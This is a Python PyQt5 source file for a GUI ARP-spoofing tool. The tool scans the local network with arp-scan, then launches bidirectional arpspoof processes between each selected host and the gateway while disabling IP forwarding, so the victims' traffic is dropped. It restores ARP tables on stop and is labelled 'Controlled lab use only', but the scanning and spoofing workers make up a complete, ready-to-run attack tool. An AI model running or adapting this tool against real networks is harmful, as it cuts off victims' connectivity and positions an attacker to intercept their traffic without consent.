#!/usr/bin/env python3
"""
multi-arpspoof-gui.py — Multi-target ARP Spoofing Tool | GUI Edition
Controlled lab use only.

Requirements:
    sudo apt install arp-scan dsniff iproute2 python3-pyqt5

Usage:
    sudo python3 multi-arpspoof-gui.py
"""

import os
import re
import signal
import subprocess
import sys
import time
from collections import OrderedDict

from PyQt5.QtCore import (Qt, QThread, pyqtSignal, QTimer, QPropertyAnimation,
                           QEasingCurve, QRect)
from PyQt5.QtGui import (QColor, QFont, QFontDatabase, QPalette, QIcon,
                          QTextCursor, QLinearGradient, QBrush, QPainter)
from PyQt5.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
    QLabel, QPushButton, QTableWidget, QTableWidgetItem, QHeaderView,
    QComboBox, QLineEdit, QTextEdit, QSplitter, QFrame, QCheckBox,
    QMessageBox, QAbstractItemView, QProgressBar, QStatusBar,
    QGroupBox, QGridLayout, QSizePolicy
)

# ──────────────────────────────────────────────
# CONFIG
# ──────────────────────────────────────────────
OUI_FILE       = "/usr/share/arp-scan/ieee-oui.txt"
RESTORE_COUNT  = 6
SPOOF_INTERVAL = 2
EXCLUDE_IFACES = {"lo", "docker0", "virbr0", "virbr0-nic", "vmnet0",
                  "vmnet1", "vmnet8", "vboxnet0"}

# ──────────────────────────────────────────────
# COLORS  (cyberpunk-terminal palette)
# ──────────────────────────────────────────────
C = {
    "bg":        "#0a0d0f",
    "bg2":       "#0e1215",
    "bg3":       "#131820",
    "panel":     "#111518",
    "border":    "#1e2832",
    "border2":   "#243040",
    "green":     "#00ff9d",
    "green_dim": "#00c97a",
    "red":       "#ff3355",
    "red_dim":   "#cc2244",
    "yellow":    "#ffd700",
    "cyan":      "#00d4ff",
    "purple":    "#bd00ff",
    "text":      "#c8d8e8",
    "text_dim":  "#5a7080",
    "text_mid":  "#8aabb8",
    "select":    "#0d2030",
    "row_alt":   "#0c1018",
    "row_sel":   "#0d2535",
    "header":    "#0e1620",
}

STYLESHEET = f"""
QMainWindow, QWidget {{
    background-color: {C['bg']};
    color: {C['text']};
    font-family: 'Consolas', 'Courier New', monospace;
    font-size: 12px;
}}
QGroupBox {{
    border: 1px solid {C['border']};
    border-radius: 4px;
    margin-top: 8px;
    padding: 6px;
    color: {C['text_mid']};
    font-size: 11px;
    letter-spacing: 1px;
}}
QGroupBox::title {{
    subcontrol-origin: margin;
    left: 8px;
    padding: 0 4px;
    color: {C['cyan']};
}}
QLabel {{
    color: {C['text']};
    background: transparent;
}}
QLineEdit {{
    background-color: {C['bg3']};
    color: {C['green']};
    border: 1px solid {C['border2']};
    border-radius: 3px;
    padding: 4px 8px;
    font-family: 'Consolas', monospace;
    selection-background-color: {C['select']};
}}
QLineEdit:focus {{
    border: 1px solid {C['cyan']};
}}
QComboBox {{
    background-color: {C['bg3']};
    color: {C['green']};
    border: 1px solid {C['border2']};
    border-radius: 3px;
    padding: 4px 8px;
    min-width: 120px;
}}
QComboBox::drop-down {{
    border: none;
    width: 20px;
}}
QComboBox::down-arrow {{
    width: 0; height: 0;
    border-left: 4px solid transparent;
    border-right: 4px solid transparent;
    border-top: 6px solid {C['cyan']};
    margin-right: 4px;
}}
QComboBox QAbstractItemView {{
    background-color: {C['bg3']};
    color: {C['text']};
    border: 1px solid {C['border2']};
    selection-background-color: {C['select']};
}}
QTableWidget {{
    background-color: {C['bg2']};
    color: {C['text']};
    gridline-color: {C['border']};
    border: 1px solid {C['border']};
    border-radius: 4px;
    selection-background-color: {C['row_sel']};
    selection-color: {C['green']};
}}
QTableWidget::item {{
    padding: 4px 8px;
    border-bottom: 1px solid {C['border']};
}}
QTableWidget::item:selected {{
    background-color: {C['row_sel']};
    color: {C['green']};
}}
QHeaderView::section {{
    background-color: {C['header']};
    color: {C['cyan']};
    border: none;
    border-right: 1px solid {C['border']};
    border-bottom: 1px solid {C['border2']};
    padding: 6px 8px;
    font-size: 11px;
    letter-spacing: 1px;
    font-weight: bold;
}}
QTextEdit {{
    background-color: {C['bg']};
    color: {C['green_dim']};
    border: 1px solid {C['border']};
    border-radius: 4px;
    font-family: 'Consolas', 'Courier New', monospace;
    font-size: 11px;
    padding: 4px;
    selection-background-color: {C['select']};
}}
QScrollBar:vertical {{
    background: {C['bg3']};
    width: 8px;
    border: none;
}}
QScrollBar::handle:vertical {{
    background: {C['border2']};
    border-radius: 4px;
    min-height: 20px;
}}
QScrollBar::handle:vertical:hover {{
    background: {C['cyan']};
}}
QScrollBar::add-line:vertical, QScrollBar::sub-line:vertical {{
    height: 0;
}}
QScrollBar:horizontal {{
    background: {C['bg3']};
    height: 8px;
    border: none;
}}
QScrollBar::handle:horizontal {{
    background: {C['border2']};
    border-radius: 4px;
}}
QStatusBar {{
    background-color: {C['bg3']};
    color: {C['text_dim']};
    border-top: 1px solid {C['border']};
    font-size: 11px;
}}
QSplitter::handle {{
    background: {C['border']};
    width: 2px;
    height: 2px;
}}
QProgressBar {{
    background-color: {C['bg3']};
    border: 1px solid {C['border']};
    border-radius: 3px;
    text-align: center;
    color: {C['text_dim']};
    height: 6px;
}}
QProgressBar::chunk {{
    background-color: {C['cyan']};
    border-radius: 2px;
}}
QCheckBox {{
    color: {C['text']};
    spacing: 6px;
}}
QCheckBox::indicator {{
    width: 14px;
    height: 14px;
    border: 1px solid {C['border2']};
    border-radius: 2px;
    background: {C['bg3']};
}}
QCheckBox::indicator:checked {{
    background-color: {C['green']};
    border-color: {C['green']};
}}
"""

# ──────────────────────────────────────────────
# BUTTON FACTORY
# ──────────────────────────────────────────────

def make_btn(text, color, hover, width=None):
    btn = QPushButton(text)
    btn.setCursor(Qt.PointingHandCursor)
    if width:
        btn.setFixedWidth(width)
    btn.setStyleSheet(f"""
        QPushButton {{
            background-color: transparent;
            color: {color};
            border: 1px solid {color};
            border-radius: 3px;
            padding: 6px 16px;
            font-family: 'Consolas', monospace;
            font-size: 12px;
            letter-spacing: 1px;
            font-weight: bold;
        }}
        QPushButton:hover {{
            background-color: {hover};
            color: {C['bg']};
            border-color: {hover};
        }}
        QPushButton:disabled {{
            color: {C['text_dim']};
            border-color: {C['border']};
            background: transparent;
        }}
    """)
    return btn


# ──────────────────────────────────────────────
# OUI TABLE
# ──────────────────────────────────────────────

_oui_table = {}

def load_oui():
    global _oui_table
    if not os.path.isfile(OUI_FILE):
        return
    with open(OUI_FILE, errors="ignore") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = line.split("\t", 1)
            if len(parts) == 2:
                _oui_table[parts[0].replace(":", "").replace("-", "").upper()] = parts[1].strip()

def mac_vendor(mac):
    return _oui_table.get(mac.replace(":", "").replace("-", "").upper()[:6], "Unknown")


# ──────────────────────────────────────────────
# INTERFACE DETECTION
# ──────────────────────────────────────────────

def list_interfaces():
    ifaces = []
    try:
        out = subprocess.check_output(["ip", "-o", "addr", "show"], text=True)
        for line in out.splitlines():
            parts = line.split()
            if len(parts) < 4 or parts[2] != "inet":
                continue
            name = parts[1]
            if name in EXCLUDE_IFACES:
                continue
            if any(name.startswith(p) for p in ("docker","br-","veth","vboxnet","vmnet","virbr")):
                continue
            ip = parts[3].split("/")[0]
            mac = "N/A"
            try:
                lo = subprocess.check_output(["ip","link","show",name], text=True)
                for ll in lo.splitlines():
                    if "link/ether" in ll:
                        mac = ll.split()[1]; break
            except Exception:
                pass
            ifaces.append({"name": name, "ip": ip, "mac": mac})
    except Exception:
        pass
    return ifaces

def get_gateway(iface):
    try:
        out = subprocess.check_output(["ip","route","show","dev",iface], text=True)
        for line in out.splitlines():
            if line.startswith("default"):
                return line.split()[2]
    except Exception:
        pass
    return ""

def enable_promisc(iface):
    subprocess.run(["ip","link","set",iface,"promisc","on"], capture_output=True)

def disable_promisc(iface):
    subprocess.run(["ip","link","set",iface,"promisc","off"], capture_output=True)

def disable_ip_forward():
    try:
        with open("/proc/sys/net/ipv4/ip_forward","w") as f:
            f.write("0\n")
    except Exception:
        pass


# ──────────────────────────────────────────────
# WORKER THREADS
# ──────────────────────────────────────────────

class ScanWorker(QThread):
    log       = pyqtSignal(str)
    device    = pyqtSignal(dict)
    finished  = pyqtSignal(int)
    progress  = pyqtSignal(int)

    def __init__(self, iface):
        super().__init__()
        self.iface = iface
        self._seen = {}

    def run(self):
        passes = [
            (["--retry=4","--bandwidth=1000000"],               "Pass 1 — fast sweep"),
            (["--retry=6","--bandwidth=256000","--timeout=2000"],"Pass 2 — slow sweep"),
            (["--retry=4","--bandwidth=512000","--randomise"],   "Pass 3 — randomised"),
        ]
        for i, (args, label) in enumerate(passes):
            self.log.emit(f"[*] {label}...")
            self.progress.emit(int((i / 3) * 100))
            try:
                result = subprocess.run(
                    ["arp-scan","--interface",self.iface,"--localnet"] + args,
                    capture_output=True, text=True, timeout=90
                )
                count = 0
                for line in result.stdout.splitlines():
                    parts = line.split("\t")
                    if len(parts) >= 2 and re.match(r"\d+\.\d+\.\d+\.\d+", parts[0]):
                        ip  = parts[0].strip()
                        mac = parts[1].strip()
                        vendor = parts[2].strip() if len(parts) > 2 else mac_vendor(mac)
                        if not vendor or vendor in ("(Unknown)",""):
                            vendor = mac_vendor(mac)
                        if ip not in self._seen:
                            self._seen[ip] = {"ip": ip, "mac": mac, "vendor": vendor}
                            self.device.emit(self._seen[ip])
                            count += 1
                self.log.emit(f"    → {count} new device(s)")
            except subprocess.TimeoutExpired:
                self.log.emit(f"  [!] {label} timed out")
        self.progress.emit(100)
        self.finished.emit(len(self._seen))


class SpoofWorker(QThread):
    log       = pyqtSignal(str)
    status    = pyqtSignal(str)
    stopped   = pyqtSignal()

    def __init__(self, targets, gateway, iface):
        super().__init__()
        self.targets  = targets
        self.gateway  = gateway
        self.iface    = iface
        self._procs   = []
        self._running = True

    def run(self):
        disable_ip_forward()
        self.log.emit("[*] IP forwarding OFF — traffic dropped (not relayed)")

        for t in self.targets:
            try:
                def ns(): os.setsid()
                p1 = subprocess.Popen(
                    ["arpspoof","-i",self.iface,"-t",t["ip"],self.gateway],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, preexec_fn=ns)
                p2 = subprocess.Popen(
                    ["arpspoof","-i",self.iface,"-t",self.gateway,t["ip"]],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, preexec_fn=ns)
                self._procs.extend([p1, p2])
                self.log.emit(f"  [+] Spoofing {t['ip']} ↔ {self.gateway}  "
                              f"(PID {p1.pid}, {p2.pid})")
            except Exception as e:
                self.log.emit(f"  [!] Failed to spoof {t['ip']}: {e}")

        self.log.emit(f"\n[+] Active on {len(self.targets)} target(s). Press STOP to end.\n")

        elapsed = 0
        while self._running:
            time.sleep(SPOOF_INTERVAL)
            elapsed += SPOOF_INTERVAL
            dead  = sum(1 for p in self._procs if p.poll() is not None)
            alive = len(self._procs) - dead
            mins, secs = divmod(elapsed, 60)
            self.status.emit(
                f"  [{mins:02d}:{secs:02d}]  "
                f"{alive}/{len(self._procs)} processes alive"
                + (f"  ⚠ {dead} died" if dead else "")
            )

    def stop(self):
        self._running = False
        self.log.emit("\n[*] Stopping spoof processes...")
        for p in self._procs:
            try:
                os.killpg(os.getpgid(p.pid), signal.SIGTERM)
            except Exception:
                try: p.terminate()
                except Exception: pass
        deadline = time.time() + 3
        for p in self._procs:
            remaining = max(0.1, deadline - time.time())
            try:
                p.wait(timeout=remaining)
            except subprocess.TimeoutExpired:
                try: os.killpg(os.getpgid(p.pid), signal.SIGKILL)
                except Exception:
                    try: p.kill()
                    except Exception: pass
            except Exception:
                pass

        self.log.emit("[*] Restoring ARP tables...")
        for t in self.targets:
            self._restore(t["ip"])
        disable_ip_forward()
        self.log.emit("[+] IP forwarding confirmed OFF")
        self.log.emit("[+] Cleanup complete.")
        self.stopped.emit()

    def _restore(self, target_ip):
        has_arping = subprocess.run(["which","arping"], capture_output=True).returncode == 0
        for _ in range(RESTORE_COUNT):
            if has_arping:
                subprocess.run(["arping","-c","1","-U","-I",self.iface,target_ip], capture_output=True)
                subprocess.run(["arping","-c","1","-U","-I",self.iface,self.gateway], capture_output=True)
            else:
                subprocess.run(["arpspoof","-i",self.iface,"-t",target_ip,self.gateway], capture_output=True)
                subprocess.run(["arpspoof","-i",self.iface,"-t",self.gateway,target_ip], capture_output=True)
            time.sleep(0.4)
        self.log.emit(f"  [~] Restored {target_ip}")


# ──────────────────────────────────────────────
# HEADER WIDGET
# ──────────────────────────────────────────────

class HeaderWidget(QWidget):
    def __init__(self):
        super().__init__()
        self.setFixedHeight(72)
        self._pulse = 0
        self._timer = QTimer(self)
        self._timer.timeout.connect(self._tick)
        self._timer.start(50)

    def _tick(self):
        self._pulse = (self._pulse + 1) % 60
        self.update()

    def paintEvent(self, event):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        w, h = self.width(), self.height()

        # Background gradient
        grad = QLinearGradient(0, 0, w, 0)
        grad.setColorAt(0.0, QColor("#0a0d0f"))
        grad.setColorAt(0.4, QColor("#0d1820"))
        grad.setColorAt(1.0, QColor("#0a0d0f"))
        p.fillRect(0, 0, w, h, QBrush(grad))

        # Bottom border line
        p.setPen(QColor(C["border2"]))
        p.drawLine(0, h-1, w, h-1)

        # Animated accent line
        import math
        alpha = int(100 + 80 * math.sin(self._pulse * 0.1))
        accent = QColor(C["cyan"])
        accent.setAlpha(alpha)
        p.setPen(accent)
        p.drawLine(0, h-1, w, h-1)

        p.end()


# ──────────────────────────────────────────────
# INDICATOR DOT
# ──────────────────────────────────────────────

class StatusDot(QLabel):
    """Animated pulsing dot for active/idle state."""
    def __init__(self):
        super().__init__("●")
        self.setFont(QFont("Consolas", 14))
        self._active = False
        self._alpha  = 255
        self._dir    = -1
        self._timer  = QTimer(self)
        self._timer.timeout.connect(self._pulse)
        self._timer.start(40)

    def set_active(self, active):
        self._active = active

    def _pulse(self):
        if not self._active:
            self.setStyleSheet(f"color: {C['text_dim']};")
            return
        self._alpha += self._dir * 8
        if self._alpha <= 80:
            self._alpha = 80; self._dir = 1
        elif self._alpha >= 255:
            self._alpha = 255; self._dir = -1
        c = QColor(C["green"])
        c.setAlpha(self._alpha)
        self.setStyleSheet(f"color: rgba({c.red()},{c.green()},{c.blue()},{self._alpha});")


# ──────────────────────────────────────────────
# MAIN WINDOW
# ──────────────────────────────────────────────

class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("MultiARPspoof  //  VM Edition")
        self.setMinimumSize(1100, 720)
        self.resize(1240, 800)

        self._spoof_worker = None
        self._scan_worker  = None
        self._devices      = []
        self._ifaces       = list_interfaces()
        self._iface_used   = None

        load_oui()
        self._build_ui()
        self._populate_ifaces()
        self._log_welcome()

    # ─────────────── BUILD UI ───────────────

    def _build_ui(self):
        central = QWidget()
        self.setCentralWidget(central)
        root = QVBoxLayout(central)
        root.setContentsMargins(0, 0, 0, 0)
        root.setSpacing(0)

        # ── HEADER ──
        header = self._build_header()
        root.addWidget(header)

        # ── TOOLBAR ──
        toolbar = self._build_toolbar()
        root.addWidget(toolbar)

        # ── MAIN SPLITTER ──
        splitter = QSplitter(Qt.Vertical)
        splitter.setContentsMargins(8, 6, 8, 6)

        # Top: device table
        self._build_table(splitter)

        # Bottom: console
        self._build_console(splitter)

        splitter.setSizes([460, 240])
        root.addWidget(splitter)

        # ── STATUS BAR ──
        self._status_bar = QStatusBar()
        self._status_dot = StatusDot()
        self._status_bar.addPermanentWidget(self._status_dot)
        self._status_label = QLabel("  Ready")
        self._status_bar.addWidget(self._status_label)
        self.setStatusBar(self._status_bar)

    def _build_header(self):
        hdr = HeaderWidget()
        layout = QHBoxLayout(hdr)
        layout.setContentsMargins(20, 0, 20, 0)

        # ASCII logo (compact)
        logo = QLabel(
            "<span style='color:#ff3355;font-size:9px;letter-spacing:0px;'>"
            "▓▒░ </span>"
            "<span style='color:#00ff9d;font-size:16px;font-weight:bold;letter-spacing:3px;'>"
            "MULTIARPSPOOF</span>"
            "<span style='color:#00d4ff;font-size:10px;'> // VM EDITION</span>"
        )
        logo.setTextFormat(Qt.RichText)
        layout.addWidget(logo)
        layout.addStretch()

        # Tag line
        tag = QLabel("[ Controlled Lab Use Only ]")
        tag.setStyleSheet(f"color:{C['text_dim']};font-size:10px;letter-spacing:2px;")
        layout.addWidget(tag)
        return hdr

    def _build_toolbar(self):
        bar = QFrame()
        bar.setStyleSheet(f"background:{C['bg3']};border-bottom:1px solid {C['border']};")
        bar.setFixedHeight(52)
        layout = QHBoxLayout(bar)
        layout.setContentsMargins(12, 0, 12, 0)
        layout.setSpacing(10)

        # Interface
        layout.addWidget(self._lbl("IFACE"))
        self._iface_combo = QComboBox()
        self._iface_combo.setFixedWidth(140)
        self._iface_combo.currentTextChanged.connect(self._on_iface_changed)
        layout.addWidget(self._iface_combo)

        layout.addWidget(self._sep())

        # Gateway
        layout.addWidget(self._lbl("GATEWAY"))
        self._gw_input = QLineEdit()
        self._gw_input.setPlaceholderText("Auto-detect")
        self._gw_input.setFixedWidth(140)
        layout.addWidget(self._gw_input)

        layout.addWidget(self._sep())

        # Scan
        self._btn_scan = make_btn("  SCAN NETWORK", C["cyan"], C["cyan"], width=150)
        self._btn_scan.clicked.connect(self._on_scan)
        layout.addWidget(self._btn_scan)

        # Progress bar
        self._scan_prog = QProgressBar()
        self._scan_prog.setFixedWidth(120)
        self._scan_prog.setFixedHeight(6)
        self._scan_prog.setRange(0, 100)
        self._scan_prog.setValue(0)
        self._scan_prog.setTextVisible(False)
        layout.addWidget(self._scan_prog)

        layout.addStretch()

        # Target count
        self._target_count = QLabel("0 targets selected")
        self._target_count.setStyleSheet(f"color:{C['text_dim']};font-size:11px;")
        layout.addWidget(self._target_count)

        layout.addWidget(self._sep())

        # Spoof / Stop
        self._btn_spoof = make_btn("▶  START SPOOF", C["green"], C["green"], width=150)
        self._btn_spoof.clicked.connect(self._on_start_spoof)
        self._btn_spoof.setEnabled(False)
        layout.addWidget(self._btn_spoof)

        self._btn_stop = make_btn("■  STOP", C["red"], C["red"], width=100)
        self._btn_stop.clicked.connect(self._on_stop_spoof)
        self._btn_stop.setEnabled(False)
        layout.addWidget(self._btn_stop)

        return bar

    def _build_table(self, parent):
        grp = QGroupBox("DISCOVERED HOSTS")
        layout = QVBoxLayout(grp)
        layout.setContentsMargins(6, 14, 6, 6)
        layout.setSpacing(4)

        # Table action bar
        tbar = QHBoxLayout()
        self._btn_selall = make_btn("SELECT ALL", C["text_mid"], C["text_mid"])
        self._btn_selall.setFixedHeight(26)
        self._btn_selall.clicked.connect(self._select_all)
        tbar.addWidget(self._btn_selall)

        self._btn_clrsel = make_btn("CLEAR", C["text_dim"], C["text_dim"])
        self._btn_clrsel.setFixedHeight(26)
        self._btn_clrsel.clicked.connect(self._clear_selection)
        tbar.addWidget(self._btn_clrsel)
        tbar.addStretch()

        self._dev_count = QLabel("No devices found")
        self._dev_count.setStyleSheet(f"color:{C['text_dim']};font-size:11px;")
        tbar.addWidget(self._dev_count)
        layout.addLayout(tbar)

        # Table
        self._table = QTableWidget(0, 6)
        self._table.setHorizontalHeaderLabels(
            ["  SELECT", "  S/N", "  IP ADDRESS", "  MAC ADDRESS", "  VENDOR", "  STATUS"])
        self._table.horizontalHeader().setSectionResizeMode(0, QHeaderView.Fixed)
        self._table.horizontalHeader().setSectionResizeMode(1, QHeaderView.Fixed)
        self._table.horizontalHeader().setSectionResizeMode(2, QHeaderView.Fixed)
        self._table.horizontalHeader().setSectionResizeMode(3, QHeaderView.Fixed)
        self._table.horizontalHeader().setSectionResizeMode(4, QHeaderView.Stretch)
        self._table.horizontalHeader().setSectionResizeMode(5, QHeaderView.Fixed)
        self._table.setColumnWidth(0, 70)
        self._table.setColumnWidth(1, 50)
        self._table.setColumnWidth(2, 150)
        self._table.setColumnWidth(3, 170)
        self._table.setColumnWidth(5, 100)
        self._table.verticalHeader().setVisible(False)
        self._table.setSelectionMode(QAbstractItemView.NoSelection)
        self._table.setShowGrid(True)
        self._table.setAlternatingRowColors(True)
        self._table.setStyleSheet(
            self._table.styleSheet() +
            f"QTableWidget {{alternate-background-color: {C['row_alt']};}}"
        )
        self._table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        layout.addWidget(self._table)

        parent.addWidget(grp)

    def _build_console(self, parent):
        grp = QGroupBox("CONSOLE OUTPUT")
        layout = QVBoxLayout(grp)
        layout.setContentsMargins(6, 14, 6, 6)

        self._console = QTextEdit()
        self._console.setReadOnly(True)
        layout.addWidget(self._console)

        # Console toolbar
        cbar = QHBoxLayout()
        btn_clr = make_btn("CLEAR LOG", C["text_dim"], C["text_dim"])
        btn_clr.setFixedHeight(24)
        btn_clr.clicked.connect(self._console.clear)
        cbar.addStretch()
        cbar.addWidget(btn_clr)
        layout.addLayout(cbar)

        parent.addWidget(grp)

    # ─────────────── HELPERS ───────────────

    def _lbl(self, text):
        l = QLabel(text)
        l.setStyleSheet(f"color:{C['text_dim']};font-size:10px;letter-spacing:1px;")
        return l

    def _sep(self):
        s = QFrame()
        s.setFrameShape(QFrame.VLine)
        s.setStyleSheet(f"color:{C['border']};")
        s.setFixedWidth(1)
        return s

    def _populate_ifaces(self):
        self._iface_combo.clear()
        for ifc in self._ifaces:
            self._iface_combo.addItem(f"{ifc['name']}  ({ifc['ip']})", ifc["name"])
        if not self._ifaces:
            self._iface_combo.addItem("No interfaces found", "")
            self._log("[!] No active interfaces. Is VM set to Bridged?", C["red"])

    def _on_iface_changed(self, text):
        iface = self._iface_combo.currentData()
        if not iface:
            return
        gw = get_gateway(iface)
        self._gw_input.setText(gw)
        self._log(f"[*] Interface selected: {iface}  |  Gateway: {gw or 'not detected'}", C["cyan"])

    def _log(self, msg, color=None):
        cursor = self._console.textCursor()
        cursor.movePosition(QTextCursor.End)
        fmt = cursor.charFormat()
        if color:
            fmt.setForeground(QColor(color))
        else:
            fmt.setForeground(QColor(C["green_dim"]))
        cursor.setCharFormat(fmt)
        cursor.insertText(msg + "\n")
        self._console.setTextCursor(cursor)
        self._console.ensureCursorVisible()

    def _log_welcome(self):
        self._log(f"  ▓▒░ MULTIARPSPOOF — VM Edition ░▒▓", C["green"])
        self._log(f"  ──────────────────────────────────", C["border2"])
        self._log(f"  Controlled lab / authorized testing only.", C["text_dim"])
        self._log(f"  [1] Select interface above.", C["text_dim"])
        self._log(f"  [2] Click SCAN NETWORK.", C["text_dim"])
        self._log(f"  [3] Check targets, click START SPOOF.", C["text_dim"])
        self._log(f"  ──────────────────────────────────\n", C["border2"])
        if os.geteuid() != 0:
            self._log("[!] NOT running as root — tool will fail!", C["red"])
            self._log("    Re-launch: sudo python3 multi-arpspoof-gui.py\n", C["yellow"])

    # ─────────────── SCAN ───────────────

    def _on_scan(self):
        iface = self._iface_combo.currentData()
        if not iface:
            self._log("[!] No interface selected.", C["red"])
            return

        # Clear table
        self._table.setRowCount(0)
        self._devices.clear()
        self._dev_count.setText("Scanning...")
        self._btn_scan.setEnabled(False)
        self._btn_spoof.setEnabled(False)
        self._scan_prog.setValue(0)
        self._iface_used = iface

        enable_promisc(iface)
        self._log(f"\n[*] Promiscuous mode ON  ({iface})", C["cyan"])
        self._log(f"[*] Starting deep scan on {iface}...", C["text"])

        self._scan_worker = ScanWorker(iface)
        self._scan_worker.log.connect(lambda m: self._log(m))
        self._scan_worker.device.connect(self._on_device_found)
        self._scan_worker.progress.connect(self._scan_prog.setValue)
        self._scan_worker.finished.connect(self._on_scan_done)
        self._scan_worker.start()

        self._status_label.setText("  Scanning...")

    def _on_device_found(self, device):
        gw = self._gw_input.text().strip() or get_gateway(self._iface_combo.currentData() or "")
        is_gw = device["ip"] == gw
        self._devices.append(device)
        row = self._table.rowCount()
        self._table.insertRow(row)

        # Col 0: checkbox (disable for gateway)
        chk_widget = QWidget()
        chk_layout = QHBoxLayout(chk_widget)
        chk_layout.setContentsMargins(0, 0, 0, 0)
        chk_layout.setAlignment(Qt.AlignCenter)
        chk = QCheckBox()
        chk.setEnabled(not is_gw)
        chk.stateChanged.connect(self._update_target_count)
        chk_layout.addWidget(chk)
        self._table.setCellWidget(row, 0, chk_widget)

        # Col 1: S/N
        sn = QTableWidgetItem(str(row + 1))
        sn.setTextAlignment(Qt.AlignCenter)
        sn.setForeground(QColor(C["text_dim"]))
        self._table.setItem(row, 1, sn)

        # Col 2: IP
        ip_item = QTableWidgetItem(f"  {device['ip']}")
        ip_item.setForeground(QColor(C["green"] if not is_gw else C["yellow"]))
        self._table.setItem(row, 2, ip_item)

        # Col 3: MAC
        mac_item = QTableWidgetItem(f"  {device['mac']}")
        mac_item.setForeground(QColor(C["text_mid"]))
        self._table.setItem(row, 3, mac_item)

        # Col 4: Vendor
        vnd = device["vendor"] + (" [GW]" if is_gw else "")
        vnd_item = QTableWidgetItem(f"  {vnd}")
        vnd_item.setForeground(QColor(C["yellow"] if is_gw else C["text_dim"]))
        self._table.setItem(row, 4, vnd_item)

        # Col 5: Status
        st_item = QTableWidgetItem("  IDLE")
        st_item.setTextAlignment(Qt.AlignCenter)
        st_item.setForeground(QColor(C["text_dim"]))
        self._table.setItem(row, 5, st_item)

        self._table.setRowHeight(row, 28)
        self._dev_count.setText(f"{len(self._devices)} device(s)")

    def _on_scan_done(self, total):
        self._btn_scan.setEnabled(True)
        self._btn_spoof.setEnabled(total > 0)
        self._scan_prog.setValue(100)
        self._log(f"\n[+] Scan complete — {total} device(s) found.\n", C["green"])
        self._status_label.setText(f"  Scan complete — {total} hosts")

    # ─────────────── SELECTION ───────────────

    def _get_chk(self, row):
        w = self._table.cellWidget(row, 0)
        if w:
            chk = w.findChild(QCheckBox)
            return chk
        return None

    def _select_all(self):
        for row in range(self._table.rowCount()):
            chk = self._get_chk(row)
            if chk and chk.isEnabled():
                chk.setChecked(True)

    def _clear_selection(self):
        for row in range(self._table.rowCount()):
            chk = self._get_chk(row)
            if chk:
                chk.setChecked(False)

    def _update_target_count(self):
        count = sum(
            1 for row in range(self._table.rowCount())
            if (chk := self._get_chk(row)) and chk.isChecked()
        )
        self._target_count.setText(f"{count} target{'s' if count != 1 else ''} selected")

    def _get_selected_targets(self):
        targets = []
        for row in range(self._table.rowCount()):
            chk = self._get_chk(row)
            if chk and chk.isChecked():
                ip  = self._table.item(row, 2).text().strip()
                mac = self._table.item(row, 3).text().strip()
                vnd = self._table.item(row, 4).text().strip()
                targets.append({"ip": ip, "mac": mac, "vendor": vnd, "_row": row})
        return targets

    # ─────────────── SPOOF ───────────────

    def _on_start_spoof(self):
        iface   = self._iface_combo.currentData() or ""
        gateway = self._gw_input.text().strip()
        targets = self._get_selected_targets()

        if not iface:
            self._log("[!] No interface selected.", C["red"]); return
        if not gateway:
            self._log("[!] No gateway set.", C["red"]); return
        if not targets:
            self._log("[!] No targets selected.", C["red"]); return

        self._log(f"\n[+] Launching spoof — {len(targets)} target(s)...", C["green"])
        for t in targets:
            self._log(f"    {t['ip']}  ({t['vendor']})", C["text"])
            self._set_row_status(t["_row"], "SPOOFING", C["green"])

        self._btn_spoof.setEnabled(False)
        self._btn_stop.setEnabled(True)
        self._btn_scan.setEnabled(False)
        self._status_dot.set_active(True)

        self._spoof_worker = SpoofWorker(targets, gateway, iface)
        self._spoof_worker.log.connect(lambda m: self._log(m))
        self._spoof_worker.status.connect(lambda m: self._status_label.setText(m))
        self._spoof_worker.stopped.connect(self._on_spoof_stopped)
        self._spoof_worker.start()

    def _on_stop_spoof(self):
        if self._spoof_worker and self._spoof_worker.isRunning():
            self._btn_stop.setEnabled(False)
            self._log("[*] Stopping...", C["yellow"])
            self._spoof_worker.stop()

    def _on_spoof_stopped(self):
        self._btn_spoof.setEnabled(True)
        self._btn_scan.setEnabled(True)
        self._btn_stop.setEnabled(False)
        self._status_dot.set_active(False)
        self._status_label.setText("  Stopped — ARP tables restored")
        if self._iface_used:
            disable_promisc(self._iface_used)
            self._log(f"[*] Promiscuous mode OFF  ({self._iface_used})", C["cyan"])
        for row in range(self._table.rowCount()):
            self._set_row_status(row, "IDLE", C["text_dim"])

    def _set_row_status(self, row, text, color):
        item = self._table.item(row, 5)
        if item:
            item.setText(f"  {text}")
            item.setForeground(QColor(color))

    # ─────────────── CLOSE ───────────────

    def closeEvent(self, event):
        if self._spoof_worker and self._spoof_worker.isRunning():
            reply = QMessageBox.question(
                self, "Active Spoof",
                "Spoofing is still active.\nStop and restore ARP tables before exiting?",
                QMessageBox.Yes | QMessageBox.No
            )
            if reply == QMessageBox.Yes:
                self._spoof_worker.stop()
                self._spoof_worker.wait(8000)
        if self._iface_used:
            disable_promisc(self._iface_used)
        disable_ip_forward()
        event.accept()


# ──────────────────────────────────────────────
# ENTRY POINT
# ──────────────────────────────────────────────

def main():
    if os.geteuid() != 0:
        print("[!] Run as root: sudo python3 multi-arpspoof-gui.py")
        # Don't hard-exit — let GUI show the warning too

    # Check deps
    missing = [t for t in ("arp-scan","arpspoof") if
               subprocess.run(["which",t], capture_output=True).returncode != 0]
    if missing:
        print(f"[!] Missing: {', '.join(missing)}")
        print(f"    sudo apt install arp-scan dsniff")
        sys.exit(1)

    app = QApplication(sys.argv)
    app.setStyleSheet(STYLESHEET)
    app.setApplicationName("MultiARPspoof")

    win = MainWindow()
    win.show()
    sys.exit(app.exec_())


if __name__ == "__main__":
    main()
